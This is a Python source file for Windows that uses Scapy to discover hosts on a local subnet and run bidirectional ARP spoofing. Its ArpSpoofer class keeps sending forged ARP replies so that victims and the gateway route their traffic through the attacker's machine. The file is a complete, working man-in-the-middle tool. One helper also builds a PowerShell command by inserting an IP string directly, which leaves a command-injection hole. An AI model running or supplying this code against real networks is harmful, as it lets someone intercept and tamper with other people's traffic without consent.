# Copyright (c) Thanh Duy-Steve Author (@thanhduykx) - original contributions. https://github.com/thanhduykx
"""ARP discovery and bidirectional ARP spoofing (Scapy / Npcap)."""
from __future__ import annotations

import logging
import re
import subprocess
import threading
import time
from concurrent.futures import ThreadPoolExecutor
import ipaddress

from scapy.all import ARP, Ether, conf, getmacbyip, sendp, srp

logger = logging.getLogger(__name__)

BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"


def ensure_iface(interface: str) -> str:
    """Make scapy use the given Windows interface name."""
    conf.iface = interface
    return interface


def _subnet_hosts(cidr: str) -> list[str]:
    network = ipaddress.ip_network(cidr, strict=False)
    return [str(host) for host in network.hosts()]


def _ping_sweep(ips: list[str], timeout_ms: int = 400) -> None:
    """Ping every host concurrently — this warms the Windows ARP cache."""
    def ping_one(ip: str) -> None:
        try:
            subprocess.run(
                ["ping", "-n", "1", "-w", str(timeout_ms), ip],
                capture_output=True, timeout=timeout_ms / 1000 + 2,
            )
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=64) as pool:
        list(pool.map(ping_one, ips))


def _read_arp_table(cidr: str) -> list[dict]:
    """Parse `arp -a` for live entries inside the subnet."""
    network = ipaddress.ip_network(cidr, strict=False)
    devices = []
    try:
        result = subprocess.run(["arp", "-a"], capture_output=True, text=True, timeout=10)
    except Exception:
        return devices
    for line in result.stdout.splitlines():
        line = line.strip()
        match = re.match(
            r"(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F]{2}(?:[-:][0-9a-fA-F]{2}){5})\s+(\S+)",
            line,
        )
        if not match:
            continue
        ip, mac, kind = match.groups()
        mac = mac.replace("-", ":").lower()
        try:
            if ipaddress.ip_address(ip) not in network:
                continue
        except ValueError:
            continue
        if mac in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff"):
            continue
        if kind.lower() != "dynamic":
            continue
        devices.append({"ip": ip, "mac": mac})
    return devices


def discover(cidr: str, interface: str, timeout: float = 2.0) -> list[dict]:
    """Find live hosts in `cidr`: ping sweep (warms ARP cache) + ARP table,
    merged with any Scapy ARP replies we manage to capture."""
    conf.verb = 0
    found: dict[str, str] = {}

    # 1) Native route: ping sweep + arp table (reliable on Windows).
    _ping_sweep(_subnet_hosts(cidr))
    for entry in _read_arp_table(cidr):
        found[entry["ip"]] = entry["mac"]

    # 2) Scapy ARP sweep as a bonus (some hosts ignore ping but answer ARP).
    try:
        ans, _ = srp(
            Ether(dst=BROADCAST_MAC) / ARP(pdst=cidr),
            iface=interface,
            timeout=timeout,
            inter=0.02,
        )
        for _, recv in ans:
            found[recv[ARP].psrc] = recv[Ether].src
    except Exception:
        pass  # capture issues on some NICs — the native path is enough

    return [{"ip": ip, "mac": mac} for ip, mac in sorted(found.items(), key=lambda x: ipaddress.ip_address(x[0]))]


def resolve_mac(ip: str, interface: str, retries: int = 3) -> str | None:
    """Resolve a MAC: Windows ARP cache first (fast, reliable), then Scapy ARP probe."""
    mac = _mac_from_arp_cache(ip)
    if mac:
        return mac
    conf.verb = 0
    for _ in range(retries):
        mac = getmacbyip(ip)
        if mac:
            return mac
        time.sleep(0.5)
    return mac


def _mac_from_arp_cache(ip: str) -> str | None:
    try:
        import subprocess

        result = subprocess.run(
            ["powershell", "-NoProfile", "-Command",
             f"(Get-NetNeighbor -IPAddress {ip} -ErrorAction Stop | Select-Object -First 1).LinkLayerAddress"],
            capture_output=True, text=True, timeout=10,
        )
        candidate = result.stdout.strip().lower()
        if re.fullmatch(r"[0-9a-f]{2}(:[0-9a-f]{2}){5}", candidate):
            return candidate
    except Exception:
        pass
    try:
        result = subprocess.run(["arp", "-a", ip], capture_output=True, text=True, timeout=10)
        for line in result.stdout.splitlines():
            if ip in line:
                match = re.search(r"([0-9a-fA-F]{2}[-:]){5}[0-9a-fA-F]{2}", line)
                if match:
                    return match.group(0).replace("-", ":").lower()
    except Exception:
        pass
    return None


class ArpSpoofer:
    """Keeps victim(s) and the gateway convinced that we are each other."""

    POISON_INTERVAL = 2.0

    def __init__(self, our_mac: str, gateway_ip: str, interface: str) -> None:
        self.our_mac = our_mac
        self.gateway_ip = gateway_ip
        self.interface = interface
        self.targets: dict[str, str] = {}  # victim_ip -> victim_mac
        self.gateway_mac: str | None = None
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._lock = threading.Lock()

    def set_targets(self, targets: dict[str, str]) -> None:
        with self._lock:
            self.targets = dict(targets)

    def start(self) -> None:
        if self.gateway_mac is None:
            self.gateway_mac = resolve_mac(self.gateway_ip, self.interface)
            if not self.gateway_mac:
                raise RuntimeError(f"Could not resolve gateway MAC for {self.gateway_ip}")
        if self._thread and self._thread.is_alive():
            return
        self._stop.clear()
        self._thread = threading.Thread(target=self._loop, name="arp-spoofer", daemon=True)
        self._thread.start()
        logger.info("ARP spoofing started (gateway=%s / %s)", self.gateway_ip, self.gateway_mac)

    def stop(self) -> None:
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=self.POISON_INTERVAL + 6)
            self._thread = None
        self._restore()
        logger.info("ARP tables restored")

    def _loop(self) -> None:
        while not self._stop.wait(self.POISON_INTERVAL):
            try:
                self._poison()
            except Exception as exc:  # pragma: no cover - lab tool, keep running
                logger.warning("ARP poison round failed: %s", exc)

    def _poison(self) -> None:
        with self._lock:
            targets = dict(self.targets)
        gw_mac = self.gateway_mac
        if not gw_mac:
            return
        for ip, mac in targets.items():
            # Tell the victim: "I am the gateway"  (psrc = gateway IP, from our MAC)
            sendp(
                Ether(dst=mac, src=self.our_mac)
                / ARP(op=2, psrc=self.gateway_ip, hwsrc=self.our_mac, pdst=ip, hwdst=mac),
                iface=self.interface,
                verbose=False,
            )
            # Tell the gateway: "I am the victim"
            sendp(
                Ether(dst=gw_mac, src=self.our_mac)
                / ARP(op=2, psrc=ip, hwsrc=self.our_mac, pdst=self.gateway_ip, hwdst=gw_mac),
                iface=self.interface,
                verbose=False,
            )

    def _restore(self) -> None:
        gw_mac = self.gateway_mac
        if not gw_mac:
            return
        with self._lock:
            targets = dict(self.targets)
        for _ in range(5):
            for ip, mac in targets.items():
                sendp(
                    Ether(dst=mac, src=gw_mac)
                    / ARP(op=2, psrc=self.gateway_ip, hwsrc=gw_mac, pdst=ip, hwdst=mac),
                    iface=self.interface,
                    verbose=False,
                )
                sendp(
                    Ether(dst=gw_mac, src=mac)
                    / ARP(op=2, psrc=ip, hwsrc=mac, pdst=self.gateway_ip, hwdst=gw_mac),
                    iface=self.interface,
                    verbose=False,
                )
            time.sleep(0.2)
